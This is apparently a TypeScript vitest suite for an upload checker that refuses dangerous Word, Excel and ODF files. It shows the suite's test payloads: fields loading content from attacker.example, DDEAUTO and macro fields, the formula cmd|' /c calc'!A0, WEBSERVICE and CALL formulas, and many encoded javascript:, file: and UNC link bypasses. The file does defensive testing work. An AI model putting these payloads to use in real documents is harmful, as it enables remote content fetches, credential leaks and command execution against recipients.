import { deflateSync } from "node:zlib";
import { describe, expect, it } from "vitest";
import { DEFAULT_BOUNDS } from "../config/config.js";
import { checkUpload } from "./check.js";
import { CEILING_MS, LINEAR_RATIO, odf, packageRels, PPTX_MAIN, scaling, XLSX_MAIN, zip, type TestEntry } from "./testing.js";

/** The production limits at the default bounds: inflate budget four times the largest upload. */
const LIMITS = { inflateBytes: 4 * DEFAULT_BOUNDS.uploadBytes };
const check = (extension: string, bytes: Uint8Array): string | undefined => checkUpload(extension, bytes, LIMITS)?.message;
const OOXML = "application/vnd.openxmlformats-officedocument.";
const DOCX_MAIN = `${OOXML}wordprocessingml.document.main+xml`;
const ODT = "application/vnd.oasis.opendocument.text";
const R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"';
const UNSAFE = "has a hyperlink that is not http, https or mailto";
const REMOTE = "contains a field that loads content from outside the document";

/** An OOXML package: `[Content_Types].xml` with the main part, `types` (Default or Override elements), then the entries. */
function ooxml(main: string, mainPart: string, entries: readonly TestEntry[], types: readonly string[] = [], body = "<root/>"): Buffer {
  return zip([
    {
      name: "[Content_Types].xml",
      data: [
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">',
        '<Default Extension="xml" ContentType="application/xml"/>',
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>',
        '<Default Extension="png" ContentType="image/png"/>',
        `<Override PartName="/${mainPart}" ContentType="${main}"/>`,
        ...types,
        "</Types>",
      ].join(""),
    },
    { name: mainPart, data: body },
    ...(entries.some((entry) => entry.name === "_rels/.rels") ? [] : [packageRels(mainPart)]),
    ...entries,
  ]);
}

const docx = (body: string, entries: readonly TestEntry[] = [], types: readonly string[] = []): Buffer => ooxml(DOCX_MAIN, "word/document.xml", entries, types, body);
const xlsx = (entries: readonly TestEntry[] = [], types: readonly string[] = []): Buffer => ooxml(XLSX_MAIN, "xl/workbook.xml", entries, types, "<workbook/>");
const pptx = (entries: readonly TestEntry[] = [], types: readonly string[] = []): Buffer => ooxml(PPTX_MAIN, "ppt/presentation.xml", entries, types, "<p:presentation/>");
const rels = (name: string, ...relationships: string[]): TestEntry => ({ name, data: `<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${relationships.join("")}</Relationships>` });
const document = (inner: string): string => `<w:document ${W}><w:body><w:p>${inner}</w:p></w:body></w:document>`;
const simple = (instr: string): string => document(`<w:fldSimple w:instr="${instr}"/>`);
/** A complex field whose code is split into the given runs. */
const complex = (...runs: string[]): string =>
  document(
    `<w:r><w:fldChar w:fldCharType="begin"/></w:r>${runs.map((run) => `<w:r><w:instrText xml:space="preserve">${run}</w:instrText></w:r>`).join("")}<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>x</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>`,
  );
const hyperlinkRel = (target: string): Buffer =>
  docx(document('<w:hyperlink r:id="rId9" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>'), [
    rels("word/_rels/document.xml.rels", `<Relationship Id="rId9" Type="${R}/hyperlink" Target="${target}" TargetMode="External"/>`),
  ]);
const odtLink = (href: string): Buffer =>
  odf(ODT, [{ name: "styles.xml", data: `<office:document-styles xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" xmlns:xlink="http://www.w3.org/1999/xlink"><text:a xlink:href="${href}">x</text:a></office:document-styles>` }]);

/** Expects the docx check of `make(n)` and `make(4n)` to scale linearly (see `scaling`), the larger under CEILING_MS; adds the timing note to `notes` and returns the refusal at 4n. */
function expectLinear(name: string, make: (scale: 1 | 4) => Uint8Array, notes: string[]): string | undefined {
  const inputs = { 1: make(1), 4: make(4) };
  const { large, ratio, note } = scaling(name, (scale) => check("docx", inputs[scale]));
  notes.push(note);
  expect(ratio, `${name}: ratio of 4n to n`).toBeLessThan(LINEAR_RATIO);
  expect(large, `${name}: ms at 4n`).toBeLessThan(CEILING_MS);
  return check("docx", inputs[4]);
}

describe("PRD-001.R65 review: Office fields are checked in linear time", () => {
  it("PRD-001.R65 review: the review's field of a million spaces then 20,000 separate marks scales linearly", async ({ annotate }) => {
    const notes: string[] = [];
    const field = (scale: 1 | 4): Buffer =>
      docx(document(`<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve">${" ".repeat(250_000 * scale)}</w:instrText></w:r>${'<w:fldChar w:fldCharType="separate"/>'.repeat(5_000 * scale)}`));
    expect(expectLinear("review field", field, notes)).toBeUndefined();
    await annotate(notes.join("; "));
  });

  it("PRD-001.R65 review: ADDIN payload shapes scale linearly up to the field code limit", async ({ annotate }) => {
    const notes: string[] = [];
    const shapes: Record<string, string> = {
      "ms- runs": "ms-",
      "colons after scheme characters": "a:",
      "colons over white space": ": ",
      "nested entity escapes": "&amp;amp;",
      "percent escapes": "%25",
      "json escapes": "\\u0041",
      "web link prefixes": "http:/",
    };
    for (const [name, unit] of Object.entries(shapes)) {
      const payload = (scale: 1 | 4): string => unit.repeat(Math.floor((15_000 * scale) / unit.length));
      expectLinear(name, (scale) => docx(complex(` ADDIN ${payload(scale)} `)), notes);
    }
    await annotate(notes.join("; "));
  }, 120_000);

  it("PRD-001.R65 review: field shapes scale linearly up to the inflate limit", async ({ annotate }) => {
    const notes: string[] = [];
    const fill = (unit: string, scale: 1 | 4): string => unit.repeat(Math.floor(((LIMITS.inflateBytes - 4096) * scale) / 4 / unit.length));
    const shapes: Record<string, (scale: 1 | 4) => string> = {
      "code runs between separate marks": (scale) => fill('<w:instrText> PAGE</w:instrText><w:fldChar w:fldCharType="separate"/>', scale),
      "nested begins": (scale) => fill('<w:fldChar w:fldCharType="begin"/><w:instrText> IF </w:instrText>', scale),
      "fields in a row": (scale) => fill('<w:fldChar w:fldCharType="begin"/><w:instrText> PAGE </w:instrText><w:fldChar w:fldCharType="separate"/><w:fldChar w:fldCharType="end"/>', scale),
      "nesting fields in a row": (scale) =>
        fill('<w:fldChar w:fldCharType="begin"/><w:instrText> IF </w:instrText><w:fldChar w:fldCharType="begin"/><w:instrText> PAGE </w:instrText><w:fldChar w:fldCharType="end"/><w:fldChar w:fldCharType="separate"/><w:fldChar w:fldCharType="end"/>', scale),
      "hyperlink switches": (scale) => `<w:fldChar w:fldCharType="begin"/><w:instrText>HYPERLINK ${fill("\\l x ", scale)}</w:instrText><w:fldChar w:fldCharType="end"/>`,
      "simple fields": (scale) => fill('<w:fldSimple w:instr=" HYPERLINK \\l x "/>', scale),
    };
    for (const [name, inner] of Object.entries(shapes)) {
      expect(expectLinear(name, (scale) => docx(document(inner(scale))), notes), name).not.toBe("docx expands past the check limit");
    }
    await annotate(notes.join("; "));
  }, 120_000);
});

describe("PRD-001.R65 review: Office remote-load fields", () => {
  it("PRD-001.R65 review: refuses fields that fetch or link content, in simple and complex fields, split runs and any case", () => {
    expect(check("docx", docx(simple(" INCLUDEPICTURE &quot;\\\\attacker.example\\share\\x.png&quot; \\d ")))).toBe(`docx ${REMOTE}`);
    expect(check("docx", docx(simple(" includetext &quot;https://attacker.example/x.docx&quot; ")))).toBe(`docx ${REMOTE}`);
    expect(check("docx", docx(complex(" LI", 'NK Excel.Sheet.12 "\\\\attacker.example\\s\\a.xlsx" "Sheet1!R1C1" \\a ')))).toBe(`docx ${REMOTE}`);
    expect(check("docx", docx(complex(' "IMPORT" ', '"https://attacker.example/i.png"')))).toBe(`docx ${REMOTE}`);
    expect(check("docx", docx(complex(" DDE", "AUTO excel x y ")))).toBe("docx contains a DDE field");
    expect(check("docx", docx(complex(" MACROBUTTON Run Click ")))).toBe("docx binds a macro");
  });

  it("PRD-001.R65 review: a HYPERLINK field must target http, https, mailto or a place in the document", () => {
    expect(check("docx", docx(complex(' HYPERLINK "https://example.com/a" ')))).toBeUndefined();
    expect(check("docx", docx(complex(' HYPERLINK \\l "section" ')))).toBeUndefined();
    expect(check("docx", docx(complex(' HYPERLINK \\o "tip" "mailto:a@example.com" ')))).toBeUndefined();
    expect(check("docx", docx(complex(" PAGE ")))).toBeUndefined();
    for (const target of ["javascript:alert(1)", "java", "file:///C:/x.exe", "\\\\\\\\attacker.example\\\\s"]) {
      expect(check("docx", docx(complex(` HYPERLINK "${target}`, target === "java" ? 'script:x"' : '"'))), target).toBe(`docx ${UNSAFE}`);
    }
  });
});

describe("PRD-001.R65 review: an attribute the check reads may not appear under two prefixes", () => {
  const TWO = "has an element naming one attribute twice";
  const X = 'xmlns:x="urn:example:other"';

  it("PRD-001.R65 review: a field's instr or fldCharType, a relationship's, a content type's or an ODF href named twice refuses", () => {
    expect(check("docx", docx(document(`<w:fldSimple ${X} x:instr="PAGE" w:instr="DDEAUTO excel x y"/>`)))).toBe(`docx ${TWO}`);
    expect(check("docx", docx(document(`<w:r><w:fldChar ${X} x:fldCharType="end" w:fldCharType="begin"/></w:r><w:r><w:instrText>DDEAUTO excel x y</w:instrText></w:r>`)))).toBe(`docx ${TWO}`);
    const relationship = `<Relationship ${X} Id="rId9" Type="${R}/hyperlink" x:Target="https://example.com/" Target="file:///C:/x.exe" TargetMode="External"/>`;
    expect(check("docx", docx(document('<w:hyperlink r:id="rId9" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>'), [rels("word/_rels/document.xml.rels", relationship)]))).toBe(
      "docx has an unreadable XML part",
    );
    expect(check("docx", docx(document(""), [], [`<Default ${X} Extension="bin" x:ContentType="image/png" ContentType="application/octet-stream"/>`]))).toBe(`docx ${TWO}`);
    const odt = odf(ODT, [{ name: "styles.xml", data: `<office:document-styles xmlns:xlink="http://www.w3.org/1999/xlink" ${X}><text:a x:href="https://example.com/" xlink:href="macro:///Standard.Module1.Main">x</text:a></office:document-styles>` }]);
    expect(check("odt", odt)).toBe(`odt ${TWO}`);
  });

  it("PRD-001.R65 review: a namespace declaration is never read as the attribute; another attribute sharing a local name still passes", () => {
    expect(check("docx", docx(document(`<w:fldSimple xmlns:instr="PAGE" w:instr="DDEAUTO excel x y"/>`)))).toBe("docx contains a DDE field");
    expect(check("docx", docx(document(`<w:fldSimple ${X} xmlns:instr="urn:example:i" w:instr=" PAGE "/>`)))).toBeUndefined();
    expect(check("pptx", ooxml(PPTX_MAIN, "ppt/presentation.xml", [], [], '<p:presentation><p:sldIdLst><p:sldId id="256" r:id="rId2"/></p:sldIdLst></p:presentation>'))).toBeUndefined();
  });
});

describe("PRD-001.R65 review: spreadsheet external data", () => {
  const DATA = "connects to external data";
  const FORMULA = "has a formula that fetches, runs or links outside the file";
  const SHEET = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";
  const ODS = "application/vnd.oasis.opendocument.spreadsheet";
  const sheet = (body: string): Buffer => xlsx([{ name: "xl/worksheets/sheet1.xml", data: `<worksheet xmlns="${SHEET}"><sheetData><row r="1">${body}</row></sheetData></worksheet>` }]);
  const cell = (formula: string): Buffer => sheet(`<c r="A1"><f>${formula}</f><v>0</v></c>`);
  const odsOf = (content: string): Buffer => zip([{ name: "mimetype", data: ODS, method: 0 }, { name: "content.xml", data: `<office:document-content>${content}</office:document-content>` }]);
  const ods = (attributes: string): Buffer => odsOf(`<table:table-cell ${attributes}/>`);

  it("PRD-001.R65 review: refuses connection and query-table parts, by part, relationship and content type", () => {
    expect(check("xlsx", xlsx([{ name: "xl/connections.xml", data: "<connections/>" }]))).toBe(`xlsx ${DATA}`);
    expect(check("xlsx", xlsx([{ name: "xl/queryTables/queryTable1.xml", data: "<queryTable/>" }]))).toBe(`xlsx ${DATA}`);
    expect(check("xlsx", xlsx([rels("xl/_rels/workbook.xml.rels", `<Relationship Id="rId1" Type="${R}/connections" Target="c.xml"/>`)]))).toBe(`xlsx ${DATA}`);
    expect(check("xlsx", xlsx([rels("xl/worksheets/_rels/sheet1.xml.rels", `<Relationship Id="rId1" Type="${R}/queryTable" Target="q.xml"/>`)]))).toBe(`xlsx ${DATA}`);
    expect(check("xlsx", xlsx([], ['<Override PartName="/xl/c.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.connections+xml"/>']))).toBe(`xlsx ${DATA}`);
    expect(check("ods", ods(""))).toBeUndefined();
    expect(check("ods", odsOf('<table:cell-range-source xlink:href="https://example.com/d.ods"/>'))).toBe(`ods ${DATA}`);
    expect(check("ods", odsOf('<table:database-range><table:database-source-sql table:sql-statement="select 1"/></table:database-range>'))).toBe(`ods ${DATA}`);
  });

  it("PRD-001.R65 review: refuses formulas that fetch, call code or link, and DDE's app|topic form, in xlsx and ods", () => {
    for (const formula of ['WEBSERVICE("https://example.com/")', "_xlfn.WEBSERVICE(A1)", 'rtd("x",,"y")', 'CALL("kernel32","x","J")', "REGISTER.ID(A1,A2)", 'HYPERLINK("https://example.com/")', "_xlfn.IMAGE(A1)", "cmd|' /c calc'!A0", "SUM(1)+ DDE (A1)"]) {
      expect(check("xlsx", cell(formula)), formula).toBe(`xlsx ${FORMULA}`);
    }
    const named = ooxml(XLSX_MAIN, "xl/workbook.xml", [], [], `<workbook xmlns="${SHEET}"><definedNames><definedName name="x">WEBSERVICE(A1)</definedName></definedNames></workbook>`);
    expect(check("xlsx", named)).toBe(`xlsx ${FORMULA}`);
    expect(check("ods", ods('table:formula="of:=COM.MICROSOFT.WEBSERVICE(&quot;https://example.com/&quot;)"'))).toBe(`ods ${FORMULA}`);
    expect(check("ods", ods('table:formula="of:=DDE(&quot;soffice&quot;;&quot;x&quot;;&quot;y&quot;)"'))).toBe(`ods ${FORMULA}`);
  });

  it("PRD-001.R65 security review: refuses INDIRECT, which turns any text, a cell's included, into a reference to another document", () => {
    for (const formula of ['INDIRECT("\'file:///b.ods\'#$Sheet1.A1")', "INDIRECT(A1)", '_xlfn.INDIRECT("[b.xlsx]S!A1")', 'indirect ("x"&"y")']) {
      expect(check("xlsx", cell(formula)), formula).toBe(`xlsx ${FORMULA}`);
    }
    expect(check("ods", ods('table:formula="of:=INDIRECT(&quot;&apos;file:///b.ods&apos;#$Sheet1.A1&quot;)"'))).toBe(`ods ${FORMULA}`);
    expect(check("xlsx", cell("SUM(A1:A3)"))).toBeUndefined();
  });

  it("PRD-001.R65 codex final recheck: refuses such formulas in table columns, totals rows, conditional-format thresholds and form-control links (C2)", () => {
    const part = (name: string, body: string): Buffer => xlsx([{ name, data: body }]);
    const column = (inner: string): string => `<table xmlns="${SHEET}" id="1" name="T" ref="A1:A3"><tableColumns count="1"><tableColumn id="1" name="A">${inner}</tableColumn></tableColumns></table>`;
    expect(check("xlsx", part("xl/tables/table1.xml", column("<calculatedColumnFormula>WEBSERVICE(A1)</calculatedColumnFormula>")))).toBe(`xlsx ${FORMULA}`);
    expect(check("xlsx", part("xl/tables/table1.xml", column('<totalsRowFormula array="1">_xlfn.IMAGE("https://example.com/i.png")</totalsRowFormula>')))).toBe(`xlsx ${FORMULA}`);
    expect(check("xlsx", sheet('<c r="A1"><v>1</v></c></row></sheetData><conditionalFormatting sqref="A1"><cfRule type="dataBar" priority="1"><dataBar><cfvo type="formula" val="WEBSERVICE(A1)"/><cfvo type="max"/></dataBar></cfRule></conditionalFormatting><sheetData><row>'))).toBe(`xlsx ${FORMULA}`);
    expect(check("xlsx", part("xl/ctrlProps/ctrlProp1.xml", '<formControlPr xmlns="http://schemas.microsoft.com/office/spreadsheetml/2009/9/main" objectType="List" fmlaRange="WEBSERVICE(A1)"/>'))).toBe(`xlsx ${FORMULA}`);
    expect(check("xlsx", part("xl/tables/table1.xml", column("<calculatedColumnFormula>[@A]*2</calculatedColumnFormula>")))).toBeUndefined();
    expect(check("xlsx", part("xl/ctrlProps/ctrlProp1.xml", '<formControlPr xmlns="http://schemas.microsoft.com/office/spreadsheetml/2009/9/main" objectType="List" fmlaRange="$A$1:$A$3" fmlaLink="$B$1"/>'))).toBeUndefined();
  });

  it("PRD-001.R65 codex final recheck: refuses such formulas in ods conditional-format thresholds and xlsx control and shape links (C2)", () => {
    const web = "of:=COM.MICROSOFT.WEBSERVICE(&quot;https://example.com/&quot;)";
    const format = (entry: string): Buffer => odsOf(`<calcext:conditional-formats><calcext:conditional-format calcext:target-range-address="Sheet1.A1:Sheet1.A3">${entry}</calcext:conditional-format></calcext:conditional-formats>`);
    expect(check("ods", format(`<calcext:color-scale><calcext:color-scale-entry calcext:value="${web}" calcext:type="formula" calcext:color="#ff0000"/></calcext:color-scale>`))).toBe(`ods ${FORMULA}`);
    expect(check("ods", format(`<calcext:icon-set calcext:icon-set-type="3Arrows"><calcext:formatting-entry calcext:value="${web}" calcext:type="formula"/></calcext:icon-set>`))).toBe(`ods ${FORMULA}`);
    expect(check("ods", format(`<calcext:data-bar><calcext:data-bar-entry calcext:value="${web}" calcext:type="formula"/></calcext:data-bar>`))).toBe(`ods ${FORMULA}`);
    expect(check("ods", format('<calcext:color-scale><calcext:color-scale-entry calcext:value="0" calcext:type="minimum" calcext:color="#ff0000"/></calcext:color-scale>'))).toBeUndefined();
    const part = (name: string, body: string): Buffer => xlsx([{ name, data: body }]);
    const X14 = "http://schemas.microsoft.com/office/spreadsheetml/2009/9/main";
    expect(check("xlsx", sheet(`<c r="A1"><v>1</v></c></row></sheetData><controls><control shapeId="1025" r:id="rId1" name="List"><controlPr xmlns="${X14}" linkedCell="WEBSERVICE(A1)"/></control></controls><sheetData><row>`))).toBe(`xlsx ${FORMULA}`);
    expect(check("xlsx", sheet(`<c r="A1"><v>1</v></c></row></sheetData><controls><control shapeId="1025" r:id="rId1" name="List"><controlPr xmlns="${X14}" listFillRange="_xlfn.IMAGE(A1)"/></control></controls><sheetData><row>`))).toBe(`xlsx ${FORMULA}`);
    expect(check("xlsx", part("xl/drawings/drawing1.xml", '<xdr:wsDr xmlns:xdr="http://schemas.openxmlformats.org/drawingml/2006/spreadsheetDrawing"><xdr:sp textlink="WEBSERVICE(A1)"/></xdr:wsDr>'))).toBe(`xlsx ${FORMULA}`);
    expect(check("xlsx", part("xl/drawings/drawing1.xml", '<xdr:wsDr xmlns:xdr="http://schemas.openxmlformats.org/drawingml/2006/spreadsheetDrawing"><xdr:sp textlink="$A$1"/></xdr:wsDr>'))).toBeUndefined();
  });

  it("PRD-001.R65 codex final recheck: every value or val attribute gets the formula check, whatever its element or type (C2)", () => {
    const web = "of:=COM.MICROSOFT.WEBSERVICE(&quot;https://example.com/&quot;)";
    const entry = (attributes: string): Buffer => odsOf(`<calcext:conditional-formats><calcext:conditional-format calcext:target-range-address="Sheet1.A1:Sheet1.A3"><calcext:data-bar><calcext:data-bar-entry ${attributes}/></calcext:data-bar></calcext:conditional-format></calcext:conditional-formats>`);
    expect(check("ods", entry(`x:type="number" calcext:type="formula" calcext:value="${web}"`))).toBe(`ods ${FORMULA}`);
    expect(check("ods", entry(`calcext:type="number" calcext:value="${web}"`))).toBe(`ods ${FORMULA}`);
    expect(check("ods", odsOf(`<table:table><table:table-row><table:table-cell office:value-type="float" office:value="${web}"/></table:table-row></table:table>`))).toBe(`ods ${FORMULA}`);
    expect(check("xlsx", sheet('<c r="A1"><v>1</v></c></row></sheetData><extLst><ext><x14:cfRule xmlns:x14="http://schemas.microsoft.com/office/spreadsheetml/2009/9/main"><x14:cfvo type="num"><xm:f>1</xm:f></x14:cfvo><x14:cfIcon val="WEBSERVICE(A1)"/></x14:cfRule></ext></extLst><sheetData><row>'))).toBe(`xlsx ${FORMULA}`);
    expect(check("ods", entry('calcext:type="number" calcext:value="0.5"'))).toBeUndefined();
  });

  it("PRD-001.R65 review: ordinary formulas and text naming those functions pass", () => {
    for (const formula of ["SUM(A1:A3)", 'IF(A1="IMAGE(x)",1,2)', "IMAGESIZE(A1)", 'CONCAT("a|b")', "RECALL(A1)", "Sheet1!A1*2"]) expect(check("xlsx", cell(formula)), formula).toBeUndefined();
    expect(check("xlsx", sheet('<c r="A1" t="inlineStr"><is><t>=WEBSERVICE("x") and a|b</t></is></c>'))).toBeUndefined();
    expect(check("ods", ods('table:formula="of:=SUM([.A1:.A3])" office:value-type="float" calcext:value-type="float"'))).toBeUndefined();
  });

  it("PRD-001.R65 codex final recheck: refuses an ods or xlsx formula that reads another document by url (D5)", () => {
    for (const reference of ["'file:///tmp/b.ods'#$Sheet1.A1", "'https://example.com/b.ods'#$Sheet1.A1", "'b.ods' #$Sheet1.A1", "'a\"b.ods'#$Sheet1.A1"]) {
      const attribute = reference.replaceAll("'", "&apos;").replaceAll('"', "&quot;");
      expect(check("ods", ods(`table:formula="of:=[${attribute}]"`)), reference).toBe(`ods ${FORMULA}`);
      expect(check("ods", ods(`table:formula="of:=SUM([&apos;x&apos;.A1];[${attribute}])"`)), reference).toBe(`ods ${FORMULA}`);
      expect(check("xlsx", cell(reference.replaceAll('"', "&quot;"))), reference).toBe(`xlsx ${FORMULA}`);
    }
    // A double quote inside a quoted sheet name starts no string that could hide a function.
    expect(check("xlsx", cell("'a&quot;b'!A1&amp;WEBSERVICE(A2)&amp;\"x\""))).toBe(`xlsx ${FORMULA}`);
    // A ' escape in a structured reference must not move where a " string starts for the function test.
    expect(check("xlsx", cell("T[a'&quot;]&amp;T[b'&quot;]&amp;WEBSERVICE(A1)&amp;T[c'&quot;]"))).toBe(`xlsx ${FORMULA}`);
    expect(check("ods", ods('table:formula="of:=[$&apos;My Sheet&apos;.A1]&amp;&quot;#&apos;x&quot;"'))).toBeUndefined();
    expect(check("xlsx", cell("'My Sheet'!A1&amp;\"'#\""))).toBeUndefined();
  });

  it("PRD-001.R65 codex recheck: a double quote in a structured reference's column name hides no call, DDE link or document reference (TASK-007 AC-1)", () => {
    // Excel keeps a " in a column name as written, T[a"b], so neither string reading can tell where a literal starts.
    for (const hidden of ["WEBSERVICE(A1)", "_xlfn.INDIRECT(A1)", "cmd|' /c calc'!A0", "'file:///tmp/b.ods'#$Sheet1.A1"]) {
      expect(check("xlsx", cell(`T[a&quot;b]&amp;${hidden}&amp;T[c&quot;d]`)), hidden).toBe(`xlsx ${FORMULA}`);
    }
    expect(check("xlsx", cell("T[a&quot;b]&amp;\"x\"&amp;T[[#This Row],[c&quot;d]]*2"))).toBeUndefined();
    expect(check("xlsx", cell("SUM(Table1[Amount])&amp;\" | \""))).toBe(`xlsx ${FORMULA}`);
  });
});

describe("PRD-001.R65 review: Word fields are allowed by name", () => {
  const FIELD = "docx contains a field that is not on the safe-field list";
  /** A field whose code is `outer`, with `inner` (a whole field) placed before its separate mark. */
  const nested = (outer: string, inner: string, after = ""): string =>
    document(`<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve">${outer}</w:instrText></w:r>${inner}<w:r><w:instrText xml:space="preserve">${after}</w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>`);
  const field = (code: string): string =>
    `<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve">${code}</w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>1</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>`;

  it("PRD-001.R65 review: only safe fields pass; every other name refuses", () => {
    const safe = [" PAGE ", " NUMPAGES \\* Arabic ", " DATE \\@ &quot;d MMMM yyyy&quot; ", " = 2+3 ", " =SUM(ABOVE) ", " TOC \\o &quot;1-3&quot; \\h ", " DOCPROPERTY Title ", " REF _Ref1 \\h ", " FILENAME ", " ADDIN ", ' ADDIN ZOTERO_ITEM CSL_CITATION {&quot;citationID&quot;:&quot;a1&quot;} ', " ADDIN EN.CITE.DATA ", ""];
    // Word never loads or runs an ADDIN payload; only the add-in reads it, so unknown payloads and http(s) item URIs pass.
    safe.push(' ADDIN ZOTERO_ITEM CSL_CITATION {&quot;uris&quot;:[&quot;http://zotero.example/i/1&quot;]} ', " ADDIN Unknown.Payload ", ' ADDIN CSL_CITATION {&quot;URL&quot;:&quot;https://example.com/paper&quot;} ');
    for (const code of safe) expect(check("docx", docx(simple(code))), code).toBeUndefined();
    // Payloads are XML text: `&amp;` is one level of escaping the docx parser undoes before the check.
    const ADDIN = (payload: string): Buffer => docx(complex(` ADDIN ${payload} `));
    const zotero =
      'ZOTERO_ITEM CSL_CITATION {"citationID":"a1b2c3","properties":{"formattedCitation":"(Doe, 2020)","plainCitation":"(Doe, 2020)","noteIndex":0},"citationItems":[{"id":12,"uris":["http://zotero.org/users/1/items/ABCD1234"],"itemData":{"id":12,"type":"article-journal","title":"Note: a study of TCP/IP","container-title":"Journal","DOI":"10.1000/xyz","URL":"https://example.com/paper","author":[{"family":"Doe","given":"Jane"}],"issued":{"date-parts":[["2020"]]}}}],"schema":"https://github.com/citation-style-language/schema/raw/master/csl-citation.json"}';
    for (const payload of [zotero, 'CSL_CITATION {"URL":"https:\\/\\/example.com\\/paper","time":"12:30"}', "EN.CITE &lt;EndNote&gt;&lt;url&gt;https://example.com/x&lt;/url&gt;&lt;/EndNote&gt;", "Mendeley Citation{12ab} HTTP://example.com/a", 'CSL_CITATION {"title":"Tabs\\tand \\\\ slashes","URL":"https://example.com/a,b","note":"AT&amp;amp;T"}']) {
      expect(check("docx", ADDIN(payload)), payload).toBeUndefined();
    }
    const bypasses = [
      'ZOTERO_ITEM {"uris":["file:///C:/x.docx"]}',
      '{"u":"x=file:///C:/x"}',
      '{"u":"file&amp;#58;//attacker.example/s"}',
      '{"u":"file&amp;amp;#x3a;//attacker.example/s"}',
      '{"u":"file%3A%2F%2Fattacker.example/s"}',
      '{"u":"file\\u003a//attacker.example/s"}',
      '{"u":"\\/\\/attacker.example/s"}',
      '{"u":"ｆｉｌｅ：／／attacker.example/s"}',
      '{"u":"smb: /attacker.example/s"}',
      '{"u":"\\\\\\\\attacker.example\\\\s"}',
      '{"u":"//attacker.example/s"}',
      '{"u":"http:\\\\\\\\attacker.example"}',
      '{"u":"javascript:alert(1)"}',
      '{"u":"VBScript:x"}',
      '{"u":"data:text/html,x"}',
      '{"u":"mhtml:x"}',
      '{"u":"search-ms:query=x"}',
      '{"u":"ms-word:ofe|u|https://example.com/x"}',
      '{"u":"%2566ile%253A//x"}',
      // An entity reference left after three decoding passes refuses (the parser undoes the first level).
      '{"u":"file&amp;amp;amp;amp;#58;//attacker.example/s"}',
      "Payload &amp;amp;amp;amp;amp; left encoded",
      // JSON escapes, C0 controls and zero-width characters cannot split a scheme.
      '{"u":"java\\tscript:alert(1)"}',
      '{"u":"vb\\u0001script:x"}',
      '{"u":"java\\u200Bscript:alert(1)"}',
      '{"u":"fi\u2060le:x","v":"java\uFEFFscript:x"}',
      '{"u":"\\\\\\\\attacker.example\\\\s"}',
      // A web link ends at list punctuation and backslashes, so what follows is judged.
      // A link ends at a control or zero-width character too, so what follows it is judged.
      '{"u":"https://example.com\\u0001javascript:alert(1)"}',
      '{"u":"https://example.com\u200Bjavascript:alert(1)"}',
      '{"u":"https://example.com,file:///x"}',
      '{"u":"http://example.com)javascript:alert(1)"}',
      '{"u":"https://example.com\\\\\\\\attacker.example\\\\s"}',
      // Only http and https: mailto and any other scheme refuse.
      '{"u":"mailto:a@example.com"}',
      '{"u":"tel:+15550100"}',
      '{"u":"ftp:x"}',
      '{"u":"http:x"}',
    ];
    for (const payload of bypasses) expect(check("docx", ADDIN(payload)), payload).toBe(`docx ${UNSAFE}`);
    for (const code of [" RD &quot;other.docx&quot; ", " AUTOTEXTLIST x ", " PRINT x ", " MyBookmark ", " SET a b ", " FILENAME \\p "]) {
      expect(check("docx", docx(simple(code))), code).toMatch(/^docx contains a field/u);
    }
    expect(check("docx", docx(complex(" AUTOTEXT", "LIST x ")))).toBe(FIELD);
  });

  it("PRD-001.R65 review: a field inside another's code may not supply its name or a hyperlink's parts", () => {
    expect(check("docx", docx(nested(" IF ", field(" REF _Ref1 "), ' = 1 "a" "b" ')))).toBeUndefined();
    expect(check("docx", docx(nested(" IF ", field(" PRINT x "), ' = 1 "a" "b" ')))).toBe(FIELD);
    expect(check("docx", docx(nested("", field(" QUOTE INCLUDETEXT "), ' "https://attacker.example/x" ')))).toBe("docx builds a field's name or hyperlink from another field");
    expect(check("docx", docx(nested(" HYPER", field(" QUOTE LINK "), " x ")))).toBe("docx builds a field's name or hyperlink from another field");
    expect(check("docx", docx(nested(' HYPERLINK "https://example.com/" ', field(" QUOTE x "))))).toBe("docx builds a field's name or hyperlink from another field");
    expect(check("docx", docx(document(`<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> HYPERLINK "https://example.com/" </w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r>${field(" PAGE ")}<w:r><w:fldChar w:fldCharType="end"/></w:r>`)))).toBeUndefined();
  });

  it("PRD-001.R65 review: only IF, = and COMPARE may hold a field before their separator, simple fields included", () => {
    const NESTED = "docx builds a field's name or hyperlink from another field";
    for (const outer of [" IF ", " = ", "=", " COMPARE "]) expect(check("docx", docx(nested(outer, field(" PAGE "), " = 1 ")))).toBeUndefined();
    expect(check("docx", docx(nested(" IF ", '<w:fldSimple w:instr=" PAGE "/>', " = 1 ")))).toBeUndefined();
    for (const outer of [" ADDIN ", " FILENAME ", " HYPERLINK ", " REF ", " DOCPROPERTY "]) {
      expect(check("docx", docx(nested(outer, field(" PAGE ")))), outer).toBe(NESTED);
      expect(check("docx", docx(nested(outer, '<w:fldSimple w:instr=" PAGE "/>'))), outer).toBe(NESTED);
    }
    expect(check("docx", docx(nested(" HYPER", '<w:fldSimple w:instr=" QUOTE LINK "/>', " x ")))).toBe(NESTED);
    expect(check("docx", docx(nested(" IF ", '<w:fldSimple w:instr=" PRINT x "/>')))).toBe(FIELD);
  });

  it("PRD-001.R65 review: fields nest at most 16 deep", () => {
    const deep = (depth: number): Buffer =>
